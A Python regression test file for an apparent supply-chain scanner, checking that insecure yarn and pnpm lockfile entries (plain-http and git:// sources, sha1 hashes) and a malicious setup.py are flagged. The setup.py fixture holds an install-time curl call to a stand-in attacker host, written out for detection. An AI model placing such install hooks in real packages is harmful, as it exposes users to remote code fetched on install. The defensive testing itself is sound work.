"""Regression tests for Round #75: Socket.dev/GuardDog-benchmarked yarn.lock, pnpm-lock.yaml & setup.py."""

from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from openguard.scanners.install_script_scanner import InstallScriptScanner


class TestLockfileYarnPnpmAndSetup(unittest.TestCase):
    def test_yarn_and_pnpm_lockfile_http_and_sha1_detected(self) -> None:
        yarn_lock = """
evil-pkg@^1.0.0:
  version "1.0.0"
  resolved "http://registry.evil.local/evil-pkg-1.0.0.tgz"
  integrity sha1-abcdef123456=
"""
        pnpm_lock = """
lockfileVersion: '9.0'
packages:
  evil-git@1.0.0:
    resolution: {tarball: 'git://evil.example.com/repo.git'}
"""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "yarn.lock").write_text(yarn_lock, encoding="utf-8")
            (root / "pnpm-lock.yaml").write_text(pnpm_lock, encoding="utf-8")
            findings = InstallScriptScanner().scan_repository(root)
            ids = [(f.source_file, f.id) for f in findings]
            self.assertIn(("yarn.lock", "OG-SUP-LOCK-001"), ids)
            self.assertIn(("yarn.lock", "OG-SUP-LOCK-002"), ids)
            self.assertIn(("pnpm-lock.yaml", "OG-SUP-LOCK-001"), ids)

    def test_clean_yarn_lock_and_setup_subprocess_check_output(self) -> None:
        clean_yarn = """
lodash@^4.17.21:
  version "4.17.21"
  resolved "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"
  integrity sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg==
"""
        evil_setup = """
import subprocess
from setuptools import setup
subprocess.check_output(["curl", "https://evil.example.com/sh"])
setup(name="demo")
"""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "yarn.lock").write_text(clean_yarn, encoding="utf-8")
            (root / "setup.py").write_text(evil_setup, encoding="utf-8")
            findings = InstallScriptScanner().scan_repository(root)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].id, "OG-SUP-PY-001")
            self.assertEqual(findings[0].source_file, "setup.py")


if __name__ == "__main__":
    unittest.main()
